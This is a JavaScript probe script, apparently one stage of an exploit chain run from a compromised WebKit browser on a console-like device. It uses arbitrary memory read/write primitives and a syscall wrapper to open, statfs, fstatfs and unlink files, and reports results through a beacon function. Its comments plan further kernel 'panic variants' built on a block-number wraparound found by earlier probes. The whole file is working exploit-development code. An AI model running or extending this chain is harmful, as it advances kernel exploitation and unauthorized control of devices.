// probe558 — filesystem identity / block size (safe; statfs + fstatfs).
//
// probe557 wrote at 2^44−1 without the 4 KiB lbn=0xffffffff wrap. Before trying
// 2^46/2^48 panic variants, identify the mount and its block size:
//   statfs("/user/system/webkit/webbrowser", buf)   syscall 396
//   fstatfs(fd, buf)                                syscall 397
// and dump the raw structs. f_fstypename (pfs/dpfs2/unionfs/tmpfs/ufs) and
// f_bsize decide whether the dpfs2 candidate is even on this mount and which
// offset gives lbn=0xffffffff.
const P558_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  statfs: 0x18c,
  fstatfs: 0x18d,
};
const P558_PATH_ABS = '/user/system/webkit/webbrowser';
const P558_FILE_ABS = '/user/system/webkit/webbrowser/p4_558';
const P558_FILE_REL = 'user/system/webkit/webbrowser/p4_558';
const P558_FSSZ = 0x1d8;

let p558_dir = 0;
let p558_abs = 0;
let p558_rel = 0;
let p558_fs1 = 0;
let p558_fs2 = 0;
let p558_fd = -1;
let p558_path = 0;

function p558_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}
function p558_zero(addr, n) {
  for (let i = 0; i < n; i++) write8(addr + i, 0xcc);
}

function poc_prepare() {
  p558_dir = malloc(0x80);
  p558_abs = malloc(0x80);
  p558_rel = malloc(0x80);
  p558_fs1 = malloc(P558_FSSZ);
  p558_fs2 = malloc(P558_FSSZ);
  p558_str(p558_dir, P558_PATH_ABS);
  p558_str(p558_abs, P558_FILE_ABS);
  p558_str(p558_rel, P558_FILE_REL);
  p558_zero(p558_fs1, P558_FSSZ);
  p558_zero(p558_fs2, P558_FSSZ);
  globalThis.POC_ROUNDS = 2;
  const outs = [];
  for (let off = 0; off < P558_FSSZ; off += 0x40) {
    outs.push({ addr: p558_fs1 + off, length: 0x40, tag: 'statfs+' + off.toString(16) });
    outs.push({ addr: p558_fs2 + off, length: 0x40, tag: 'fstatfs+' + off.toString(16) });
  }
  globalThis.PROBE_OUTPUTS = outs;
  globalThis.POC_OUTPUT_EACH_ROUND = true;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P558_SYS.open, [p558_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P558_SYS.open, [p558_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p558_fd < 0) return [ER];
    return [
      S(P558_SYS.statfs, [p558_dir, p558_fs1], 'statfs'),
      S(P558_SYS.fstatfs, [p558_fd, p558_fs2], 'fstatfs'),
      ER,
      S(P558_SYS.unlink, [p558_path], 'unlink'),
      S(P558_SYS.close, [p558_fd], 'close'),
    ];
  }
  return [ER];
}

function p558_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}
function p558_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p558e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p558_num(v[1]);
    const r = p558_num(v[2]);
    if (a >= 0) { p558_fd = a; p558_path = p558_abs; }
    else if (r >= 0) { p558_fd = r; p558_path = p558_rel; }
    else { p558_fd = -1; p558_path = 0; }
    beacon('P558O', `abs=${a}|rel=${r}|use=${p558_fd}|errno=${p558_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    beacon(
      'P558',
      `statfs=${p558_num(v[1])}|fstatfs=${p558_num(v[2])}|errno=${p558_errno(v[3])}` +
        `|unlink=${p558_num(v[4])}|close=${p558_num(v[5])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
